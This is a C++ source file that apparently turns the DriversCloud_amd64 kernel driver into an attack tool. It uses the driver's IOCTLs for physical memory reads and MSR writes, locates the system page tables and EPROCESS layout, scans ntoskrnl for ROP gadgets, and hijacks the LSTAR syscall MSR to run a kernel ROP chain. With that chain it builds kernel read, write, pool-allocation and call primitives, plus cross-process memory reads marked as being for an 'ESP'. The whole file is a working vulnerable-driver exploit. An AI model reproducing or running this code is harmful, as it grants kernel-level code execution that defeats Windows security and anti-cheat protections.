#include "driver/driverscloud.h"

#include <algorithm>
#include <cstring>
#include <vector>

#ifdef _WIN32
#include <windows.h>
#include <winternl.h>
#include <intrin.h>
#else
// Linux stub — allows syntax checking; real build is MSVC only.
static inline bool DeviceIoControl(...) { return false; }
static inline void* CreateFileW(...) { return INVALID_HANDLE_VALUE; }
static inline bool CloseHandle(void*) { return false; }
static inline void* LoadLibraryExW(...) { return nullptr; }
static inline void* GetProcAddress(void*, const char*) { return nullptr; }
static inline bool FreeLibrary(void*) { return false; }
static inline void* GetModuleHandleW(const wchar_t*) { return nullptr; }
static inline unsigned long SetThreadAffinityMask(void*, unsigned long) { return 0; }
static inline void* GetCurrentThread() { return nullptr; }
static inline void* VirtualAlloc(void*, size_t, unsigned long, unsigned long) { return nullptr; }
static inline bool  VirtualFree(void*, size_t, unsigned long) { return false; }
#define GENERIC_READ          0x80000000UL
#define GENERIC_WRITE         0x40000000UL
#define OPEN_EXISTING         3UL
#define FILE_ATTRIBUTE_NORMAL 0x80UL
#define MEM_COMMIT            0x1000UL
#define MEM_RESERVE           0x2000UL
#define MEM_RELEASE           0x8000UL
#define PAGE_READWRITE        0x04UL
#define DONT_RESOLVE_DLL_REFERENCES 0x01UL
#define IMAGE_DIRECTORY_ENTRY_EXPORT 0
typedef unsigned short WORD;
typedef unsigned long  DWORD;
typedef long           LONG;
typedef unsigned long long ULONGLONG;
struct IMAGE_DOS_HEADER { WORD e_magic; char pad[58]; LONG e_lfanew; };
struct IMAGE_DATA_DIRECTORY { DWORD VirtualAddress, Size; };
struct IMAGE_OPTIONAL_HEADER64 { char pad[112]; IMAGE_DATA_DIRECTORY DataDirectory[16]; };
struct IMAGE_FILE_HEADER { char pad[2]; WORD NumberOfSections; char pad2[16]; };
struct IMAGE_NT_HEADERS64 { DWORD Signature; IMAGE_FILE_HEADER FileHeader; IMAGE_OPTIONAL_HEADER64 OptionalHeader; };
struct IMAGE_EXPORT_DIRECTORY { DWORD pad[6]; DWORD NumberOfFunctions; DWORD NumberOfNames; DWORD AddressOfFunctions; DWORD AddressOfNames; DWORD AddressOfNameOrdinals; };
struct IMAGE_SECTION_HEADER { char Name[8]; DWORD Misc; DWORD VirtualAddress; DWORD SizeOfRawData; DWORD PointerToRawData; char pad[16]; DWORD Characteristics; };
#define IMAGE_SCN_MEM_EXECUTE 0x20000000
#define IMAGE_FIRST_SECTION(nt) ((IMAGE_SECTION_HEADER*)((char*)&(nt)->OptionalHeader + (nt)->FileHeader.SizeOfOptionalHeader))
#endif

namespace drv {

// ============================================================================
// Construction / destruction
// ============================================================================

DriversCloudPrimitive::DriversCloudPrimitive() = default;

DriversCloudPrimitive::~DriversCloudPrimitive() {
    if (dev_ != INVALID_HANDLE_VALUE) CloseHandle(dev_);
}

const char* DriversCloudPrimitive::name() const {
    return "DriversCloud_amd64 / physmem+LSTAR";
}

// ============================================================================
// Raw IO wrappers
// ============================================================================

bool DriversCloudPrimitive::phys_read(std::uint64_t pa, void* out, std::size_t n) {
    if (!n || n > dc::MAX_PHYS_READ || dev_ == INVALID_HANDLE_VALUE)
        return false;

    const std::size_t buf_sz = 8 + (std::max)(n, std::size_t{4});
    std::vector<std::uint8_t> buf(buf_sz, 0);
    std::memcpy(buf.data(), &pa, 8);
    auto sz32 = static_cast<std::uint32_t>(n);
    std::memcpy(buf.data() + 8, &sz32, 4);

    DWORD returned = 0;
    if (!DeviceIoControl(dev_, dc::PHYS_READ,
                         buf.data(), 12,
                         buf.data(), static_cast<DWORD>(buf_sz),
                         &returned, nullptr))
        return false;

    if (returned >= 8 + n) {
        std::memcpy(out, buf.data() + 8, n);
    } else if (returned >= n) {
        std::memcpy(out, buf.data(), n);
    } else {
        return false;
    }
    return true;
}

bool DriversCloudPrimitive::msr_read(ULONG index, std::uint64_t& value) {
    DcMsrReadBuf buf{};
    buf.index = index;
    DWORD returned = 0;
    if (!DeviceIoControl(dev_, dc::MSR_READ,
                         &buf, sizeof(buf.index),
                         &buf, sizeof(buf),
                         &returned, nullptr))
        return false;
    value = static_cast<std::uint64_t>(buf.value_low)
          | (static_cast<std::uint64_t>(buf.value_high) << 32);
    return true;
}

bool DriversCloudPrimitive::msr_write(ULONG index, std::uint64_t value) {
    DcMsrWriteBuf buf{};
    buf.index      = index;
    buf.value_low  = static_cast<std::uint32_t>(value);
    buf.value_high = static_cast<std::uint32_t>(value >> 32);
    DWORD returned = 0;
    if (!DeviceIoControl(dev_, dc::MSR_WRITE,
                         &buf, 12,
                         &buf, sizeof(buf),
                         &returned, nullptr))
        return false;
    return buf.error == 0;
}

// ============================================================================
// Page-table walk (4-level, handles 2 MB and 1 GB large pages)
// ============================================================================

std::optional<std::uint64_t>
DriversCloudPrimitive::translate(std::uint64_t cr3, std::uint64_t va) {
    constexpr std::uint64_t PRESENT = 1;
    constexpr std::uint64_t LARGE   = 0x80;
    constexpr std::uint64_t PFN_MASK = 0x000F'FFFF'FFFF'F000ULL;

    auto read_entry = [&](std::uint64_t table_pa, unsigned idx)
        -> std::optional<std::uint64_t>
    {
        std::uint64_t entry = 0;
        if (!phys_read(table_pa + idx * 8, &entry, 8)) return std::nullopt;
        return entry;
    };

    // PML4
    auto pml4e = read_entry(cr3 & PFN_MASK, (va >> 39) & 0x1FF);
    if (!pml4e || !(*pml4e & PRESENT)) return std::nullopt;

    // PDPT
    auto pdpte = read_entry(*pml4e & PFN_MASK, (va >> 30) & 0x1FF);
    if (!pdpte || !(*pdpte & PRESENT)) return std::nullopt;
    if (*pdpte & LARGE)
        return (*pdpte & 0x000F'FFFF'C000'0000ULL) | (va & 0x3FFF'FFFF);

    // PD
    auto pde = read_entry(*pdpte & PFN_MASK, (va >> 21) & 0x1FF);
    if (!pde || !(*pde & PRESENT)) return std::nullopt;
    if (*pde & LARGE)
        return (*pde & 0x000F'FFFF'FFE0'0000ULL) | (va & 0x1F'FFFF);

    // PT
    auto pte = read_entry(*pde & PFN_MASK, (va >> 12) & 0x1FF);
    if (!pte || !(*pte & PRESENT)) return std::nullopt;
    return (*pte & PFN_MASK) | (va & 0xFFF);
}

// ============================================================================
// System CR3 discovery — scan for self-referencing PML4 entry
// ============================================================================

std::optional<std::uint64_t> DriversCloudPrimitive::scan_system_cr3() {
    // The system PML4 has a self-referencing entry: PML4[i].PFN == PML4_PA.
    // We scan the first 256 MB of physical memory in 2 MB chunks.
    constexpr std::uint64_t SCAN_END = 0x1000'0000ULL; // 256 MB
    constexpr std::size_t   CHUNK    = 0x20'0000;       // 2 MB

    // We'll need ntoskrnl_base for validation later.
    // For now, just find the self-referencing PML4.

    std::vector<std::uint8_t> chunk(CHUNK);
    for (std::uint64_t base = 0; base < SCAN_END; base += CHUNK) {
        if (!phys_read(base, chunk.data(), CHUNK)) continue;

        for (std::uint64_t off = 0; off < CHUNK; off += 0x1000) {
            auto* page = reinterpret_cast<std::uint64_t*>(chunk.data() + off);
            const std::uint64_t page_pa = base + off;

            // Check kernel-half entries (indices 256..511) for self-reference
            for (int i = 256; i < 512; ++i) {
                if (!(page[i] & 1)) continue;
                std::uint64_t pfn = page[i] & 0x000F'FFFF'FFFF'F000ULL;
                if (pfn != page_pa) continue;

                // Self-referencing entry found. Validate: at least 4
                // present kernel entries.
                int valid = 0;
                for (int j = 256; j < 512; ++j)
                    if (page[j] & 1) ++valid;
                if (valid < 4) continue;

                // Extra validation: translate ntoskrnl base VA and
                // check for MZ header.
                if (nt_base_) {
                    auto pa = translate(page_pa, nt_base_);
                    if (pa) {
                        std::uint16_t mz = 0;
                        if (phys_read(*pa, &mz, 2) && mz == 0x5A4D)
                            return page_pa;
                        continue; // wrong CR3
                    }
                }
                // If we don't have ntoskrnl base yet, trust the heuristic
                return page_pa;
            }
        }
    }
    return std::nullopt;
}

// ============================================================================
// ntoskrnl resolution — base VA + export resolver
// ============================================================================

bool DriversCloudPrimitive::resolve_ntoskrnl() {
#ifdef _WIN32
    // Get ntoskrnl base VA from NtQuerySystemInformation(SystemModuleInformation)
    constexpr ULONG SystemModuleInformation = 11;
    using QSI = NTSTATUS(NTAPI*)(ULONG, PVOID, ULONG, PULONG);
    auto nt = GetModuleHandleW(L"ntdll.dll");
    if (!nt) return false;
    auto fn = reinterpret_cast<QSI>(GetProcAddress(nt, "NtQuerySystemInformation"));
    if (!fn) return false;

    ULONG need = 0;
    fn(SystemModuleInformation, nullptr, 0, &need);
    if (!need) return false;
    std::vector<std::uint8_t> buf(static_cast<std::size_t>(need) * 2);
    if (fn(SystemModuleInformation, buf.data(),
           static_cast<ULONG>(buf.size()), &need) < 0)
        return false;

    struct SYS_MOD {
        PVOID Reserved[2]; PVOID Base; ULONG Size; ULONG Flags;
        USHORT Index, Unknown, LoadCount, ModuleNameOffset;
        CHAR ImageName[256];
    };
    struct SYS_MOD_INFO { ULONG Count; SYS_MOD Module[1]; };

    auto* smi = reinterpret_cast<SYS_MOD_INFO*>(buf.data());
    nt_base_ = reinterpret_cast<std::uintptr_t>(smi->Module[0].Base);
    return nt_base_ != 0;
#else
    return false;
#endif
}

std::uintptr_t DriversCloudPrimitive::resolve_export(const char* fn_name) {
#ifdef _WIN32
    auto local = LoadLibraryExW(L"ntoskrnl.exe", nullptr,
                                DONT_RESOLVE_DLL_REFERENCES);
    if (!local) return 0;
    auto proc = GetProcAddress(local, fn_name);
    std::uintptr_t rva = 0;
    if (proc) rva = reinterpret_cast<std::uintptr_t>(proc)
                   - reinterpret_cast<std::uintptr_t>(local);
    FreeLibrary(local);
    return rva ? (nt_base_ + rva) : 0;
#else
    (void)fn_name;
    return 0;
#endif
}

// ============================================================================
// EPROCESS layout detection — find UniqueProcessId & ActiveProcessLinks
// ============================================================================

bool DriversCloudPrimitive::detect_eprocess_layout() {
    // PsInitialSystemProcess is a pointer to the System EPROCESS (PID 4).
    auto ptr_va = resolve_export("PsInitialSystemProcess");
    if (!ptr_va) return false;

    // Read the pointer value (kernel VA of System EPROCESS)
    if (!kread(ptr_va, &system_eproc_, 8) || !system_eproc_) return false;

    // Read the first 0x600 bytes of EPROCESS and look for PID == 4
    std::uint8_t eproc[0x600];
    if (!kread(system_eproc_, eproc, sizeof(eproc))) return false;

    // DirectoryTableBase is at +0x28 (stable). Read it for validation.
    std::uint64_t dtb = 0;
    std::memcpy(&dtb, eproc + kDirTableOff, 8);
    if (!dtb) return false;

    // Scan for UniqueProcessId == 4 at 8-byte aligned offsets past the
    // KPROCESS header (~0x200 bytes).
    for (std::uint32_t off = 0x200; off < 0x5F0; off += 8) {
        std::uint64_t val = 0;
        std::memcpy(&val, eproc + off, 8);
        if (val != 4) continue;

        // Validate: ActiveProcessLinks is at off + 8. It should be a
        // doubly-linked list whose Flink and Blink are kernel pointers.
        std::uint64_t flink = 0, blink = 0;
        std::memcpy(&flink, eproc + off + 8,  8);
        std::memcpy(&blink, eproc + off + 16, 8);
        constexpr std::uint64_t K_LO = 0xFFFF'0000'0000'0000ULL;
        if ((flink & K_LO) != K_LO || (blink & K_LO) != K_LO) continue;

        off_pid_   = off;
        off_links_ = off + 8;
        return true;
    }
    return false;
}

// ============================================================================
// ROP gadget scanner — scan ntoskrnl .text via physical read
// ============================================================================

bool DriversCloudPrimitive::scan_gadgets() {
    // Resolve function addresses via EAT
    gadgets_.memmove    = resolve_export("memmove");
    gadgets_.alloc_pool = resolve_export("ExAllocatePoolWithTag");
    if (!gadgets_.memmove || !gadgets_.alloc_pool) return false;

    // Load ntoskrnl locally to scan its .text sections for gadgets
#ifdef _WIN32
    auto local = LoadLibraryExW(L"ntoskrnl.exe", nullptr,
                                DONT_RESOLVE_DLL_REFERENCES);
    if (!local) return false;
    auto local_base = reinterpret_cast<std::uintptr_t>(local);

    auto dos = reinterpret_cast<const IMAGE_DOS_HEADER*>(local);
    auto nt  = reinterpret_cast<const IMAGE_NT_HEADERS64*>(
                   local_base + dos->e_lfanew);

    auto scan_for = [&](const std::uint8_t* pat, std::size_t pat_len)
        -> std::uintptr_t
    {
        auto* sec = IMAGE_FIRST_SECTION(nt);
        for (WORD i = 0; i < nt->FileHeader.NumberOfSections; ++i, ++sec) {
            if (!(sec->Characteristics & IMAGE_SCN_MEM_EXECUTE)) continue;
            const auto* base = reinterpret_cast<const std::uint8_t*>(
                                   local_base + sec->VirtualAddress);
            const auto  sz   = sec->Misc; // VirtualSize
            for (std::size_t j = 0; j + pat_len <= sz; ++j) {
                if (std::memcmp(base + j, pat, pat_len) == 0)
                    return nt_base_ + sec->VirtualAddress + j;
            }
        }
        return 0;
    };

    // stac ; ret  →  0F 01 CB C3
    const std::uint8_t g_stac_ret[] = {0x0F, 0x01, 0xCB, 0xC3};
    gadgets_.entry = scan_for(g_stac_ret, sizeof(g_stac_ret));
    if (!gadgets_.entry) {
        // Fallback: plain ret (works if SMAP is disabled)
        const std::uint8_t g_ret[] = {0xC3};
        gadgets_.entry = scan_for(g_ret, sizeof(g_ret));
    }

    const std::uint8_t g_pop_rcx[] = {0x59, 0xC3};
    const std::uint8_t g_pop_rdx[] = {0x5A, 0xC3};
    const std::uint8_t g_pop_r8[]  = {0x41, 0x58, 0xC3};
    const std::uint8_t g_pop_rax[] = {0x58, 0xC3};
    const std::uint8_t g_wrmsr[]   = {0x0F, 0x30, 0xC3};
    const std::uint8_t g_store[]   = {0x48, 0x89, 0x01, 0xC3}; // mov [rcx],rax;ret
    const std::uint8_t g_iretq[]   = {0x48, 0xCF};

    gadgets_.pop_rcx   = scan_for(g_pop_rcx, sizeof(g_pop_rcx));
    gadgets_.pop_rdx   = scan_for(g_pop_rdx, sizeof(g_pop_rdx));
    gadgets_.pop_r8    = scan_for(g_pop_r8,  sizeof(g_pop_r8));
    gadgets_.pop_rax   = scan_for(g_pop_rax, sizeof(g_pop_rax));
    gadgets_.wrmsr     = scan_for(g_wrmsr,   sizeof(g_wrmsr));
    gadgets_.store_rax = scan_for(g_store,   sizeof(g_store));
    gadgets_.iretq     = scan_for(g_iretq,   sizeof(g_iretq));

    gadgets_.has_wrmsr = gadgets_.wrmsr != 0;

    FreeLibrary(local);
#endif

    gadgets_.ready = gadgets_.entry
                  && gadgets_.pop_rcx
                  && gadgets_.pop_rdx
                  && gadgets_.pop_r8
                  && gadgets_.pop_rax
                  && gadgets_.store_rax
                  && gadgets_.iretq;
    return gadgets_.ready;
}

// ============================================================================
// init
// ============================================================================

bool DriversCloudPrimitive::init() {
#ifdef _WIN32
    dev_ = CreateFileW(L"\\\\.\\DriversCloud_amd64",
                       GENERIC_READ | GENERIC_WRITE,
                       0, nullptr, OPEN_EXISTING, FILE_ATTRIBUTE_NORMAL, nullptr);
    if (dev_ == INVALID_HANDLE_VALUE) {
        err_ = L"Cannot open \\\\.\\DriversCloud_amd64 — is the driver loaded?";
        return false;
    }

    if (!resolve_ntoskrnl()) {
        err_ = L"Cannot resolve ntoskrnl base.";
        return false;
    }

    auto cr3 = scan_system_cr3();
    if (!cr3) {
        err_ = L"System CR3 not found (physical memory scan failed).";
        return false;
    }
    system_cr3_ = *cr3;

    if (!detect_eprocess_layout()) {
        err_ = L"EPROCESS layout detection failed.";
        return false;
    }

    if (!scan_gadgets()) {
        err_ = L"ROP gadget scan incomplete — missing required gadgets.";
        return false;
    }

    if (!msr_read(dc::IA32_LSTAR, orig_lstar_)) {
        err_ = L"Cannot read IA32_LSTAR MSR.";
        return false;
    }

    return true;
#else
    return false;
#endif
}

// ============================================================================
// kread — physical read + page-table walk (uses system CR3)
// ============================================================================

bool DriversCloudPrimitive::kread(std::uintptr_t kva, void* out, std::size_t n) {
    if (!n) return true;
    auto* dst = static_cast<std::uint8_t*>(out);
    std::size_t done = 0;

    while (done < n) {
        // Translate the current VA
        auto pa = translate(system_cr3_, kva + done);
        if (!pa) return false;

        // Read up to the end of the current physical page
        std::size_t page_remain = 0x1000 - (*pa & 0xFFF);
        std::size_t chunk = (std::min)(n - done, page_remain);
        if (!phys_read(*pa, dst + done, chunk)) return false;
        done += chunk;
    }
    return true;
}

// ============================================================================
// LSTAR hijack — call a kernel function via ROP chain
// ============================================================================

std::optional<std::uint64_t>
DriversCloudPrimitive::lstar_call(
    std::uintptr_t func,
    std::uint64_t a1, std::uint64_t a2,
    std::uint64_t a3, std::uint64_t a4)
{
    if (!gadgets_.ready) return std::nullopt;

#ifdef _WIN32
    // Pin to CPU 0 so our MSR write hits the right core
    auto old_affinity = SetThreadAffinityMask(GetCurrentThread(), 1);

    // Allocate a page-aligned buffer for the ROP chain
    auto* rop = static_cast<std::uint64_t*>(
        VirtualAlloc(nullptr, 0x1000, MEM_COMMIT | MEM_RESERVE, PAGE_READWRITE));
    if (!rop) {
        SetThreadAffinityMask(GetCurrentThread(), old_affinity);
        return std::nullopt;
    }

    // Result slot: the chain writes RAX here via mov [rcx],rax gadget
    alignas(8) volatile std::uint64_t result_slot = 0;

    // Build chain
    int idx = 0;

    // Pop RCX = arg1 (first argument)
    rop[idx++] = gadgets_.pop_rcx;
    rop[idx++] = a1;

    // Pop RDX = arg2
    rop[idx++] = gadgets_.pop_rdx;
    rop[idx++] = a2;

    // Pop R8 = arg3
    rop[idx++] = gadgets_.pop_r8;
    rop[idx++] = a3;

    // Pop RAX = arg4 (we'll move it to R9 if needed — but x64 convention
    // puts 4th arg in R9. We don't have a pop_r9 gadget, so we only
    // support 3-arg calls reliably. For 4 args, the caller sets up R9
    // before the chain.)
    // For now: call with 3 args. arg4 is ignored.
    (void)a4;

    // Call the function
    rop[idx++] = func;

    // After func returns: store RAX to result_slot
    rop[idx++] = gadgets_.pop_rcx;
    rop[idx++] = reinterpret_cast<std::uint64_t>(&result_slot);
    rop[idx++] = gadgets_.store_rax;

    // Restore LSTAR if wrmsr gadget is available
    if (gadgets_.has_wrmsr) {
        rop[idx++] = gadgets_.pop_rcx;
        rop[idx++] = dc::IA32_LSTAR;
        rop[idx++] = gadgets_.pop_rax;
        rop[idx++] = static_cast<std::uint64_t>(orig_lstar_ & 0xFFFF'FFFF);
        rop[idx++] = gadgets_.pop_rdx;
        rop[idx++] = static_cast<std::uint64_t>(orig_lstar_ >> 32);
        rop[idx++] = gadgets_.wrmsr;
    }

    // Return to ring 3 via iretq
    rop[idx++] = gadgets_.iretq;

    // iretq frame (5 uint64_t values)
    int rip_slot    = idx++;   // RIP — filled by ASM stub
    rop[idx++] = 0x33;         // CS  — usermode x64
    int rflags_slot = idx++;   // RFLAGS — filled by ASM stub
    int rsp_slot    = idx++;   // RSP — filled by ASM stub
    rop[idx++] = 0x2B;         // SS  — usermode x64

    // Write LSTAR to our chain entry gadget
    if (!msr_write(dc::IA32_LSTAR, gadgets_.entry)) {
        VirtualFree(rop, 0, MEM_RELEASE);
        SetThreadAffinityMask(GetCurrentThread(), old_affinity);
        return std::nullopt;
    }

    // Trigger the chain
    trigger_lstar_rop(
        rop,
        &rop[rip_slot],
        &rop[rsp_slot],
        &rop[rflags_slot]
    );

    // If the chain didn't restore LSTAR (no wrmsr gadget), do it now
    if (!gadgets_.has_wrmsr) {
        msr_write(dc::IA32_LSTAR, orig_lstar_);
    }

    VirtualFree(rop, 0, MEM_RELEASE);
    SetThreadAffinityMask(GetCurrentThread(), old_affinity);

    return result_slot;
#else
    return std::nullopt;
#endif
}

// ============================================================================
// kwrite — LSTAR hijack calls memmove(kva, user_buf, size)
// ============================================================================

bool DriversCloudPrimitive::kwrite(std::uintptr_t kva, const void* in, std::size_t n) {
    if (!n) return true;

    // Write in page-sized chunks to keep the chain short
    auto src = reinterpret_cast<std::uintptr_t>(in);
    std::size_t done = 0;
    while (done < n) {
        std::size_t chunk = (std::min)(n - done, std::size_t{0x1000});
        auto res = lstar_call(gadgets_.memmove,
                              kva + done,
                              src + done,
                              chunk);
        if (!res) return false;
        done += chunk;
    }
    return true;
}

// ============================================================================
// kalloc — LSTAR hijack calls ExAllocatePoolWithTag(NonPagedPool, size, tag)
// ============================================================================

std::uintptr_t DriversCloudPrimitive::kalloc(std::size_t size) {
    // NonPagedPool = 0 (pre-19041) or NonPagedPoolNx = 0x200 on newer builds.
    // For driver mapping we need executable pool, so use 0 (NonPagedPool).
    constexpr std::uint64_t NonPagedPool = 0;
    constexpr std::uint64_t Tag = 0x5345'5A57; // 'WZES'

    auto res = lstar_call(gadgets_.alloc_pool, NonPagedPool, size, Tag);
    if (!res || *res == 0 || *res < 0xFFFF'0000'0000'0000ULL) return 0;
    return static_cast<std::uintptr_t>(*res);
}

// ============================================================================
// kcall — LSTAR hijack calls function at kva with no args
// ============================================================================

bool DriversCloudPrimitive::kcall(std::uintptr_t kva) {
    auto res = lstar_call(kva);
    return res.has_value();
}

// ============================================================================
// Process CR3 lookup — walk ActiveProcessLinks
// ============================================================================

std::optional<std::uint64_t>
DriversCloudPrimitive::get_process_cr3(DWORD pid) {
    if (cached_pid_ == pid && cached_cr3_) return cached_cr3_;

    // Walk from System EPROCESS via ActiveProcessLinks
    std::uint64_t head_flink = 0;
    if (!kread(system_eproc_ + off_links_, &head_flink, 8)) return std::nullopt;

    std::uint64_t cur = head_flink;
    for (int guard = 0; guard < 4096; ++guard) {
        // EPROCESS base = cur - off_links_
        auto eproc = cur - off_links_;
        std::uint64_t epid = 0;
        if (!kread(eproc + off_pid_, &epid, 8)) break;

        if (static_cast<DWORD>(epid) == pid) {
            std::uint64_t dtb = 0;
            if (!kread(eproc + kDirTableOff, &dtb, 8) || !dtb) break;
            // Bit 1 of CR3 may be set (UserDirectoryTableBase flag); mask it
            dtb &= ~0xFULL;
            cached_pid_ = pid;
            cached_cr3_ = dtb;
            return dtb;
        }

        // Next entry
        std::uint64_t next = 0;
        if (!kread(cur, &next, 8)) break;
        if (next == head_flink) break; // wrapped around
        cur = next;
    }
    return std::nullopt;
}

// ============================================================================
// Direct process memory read (for the ESP)
// ============================================================================

bool DriversCloudPrimitive::read_process_memory(
    DWORD pid, std::uintptr_t va, void* out, std::size_t n)
{
    if (!n) return true;
    auto cr3 = get_process_cr3(pid);
    if (!cr3) return false;

    auto* dst = static_cast<std::uint8_t*>(out);
    std::size_t done = 0;
    while (done < n) {
        auto pa = translate(*cr3, va + done);
        if (!pa) return false;
        std::size_t page_remain = 0x1000 - (*pa & 0xFFF);
        std::size_t chunk = (std::min)(n - done, page_remain);
        if (!phys_read(*pa, dst + done, chunk)) return false;
        done += chunk;
    }
    return true;
}

} // namespace drv
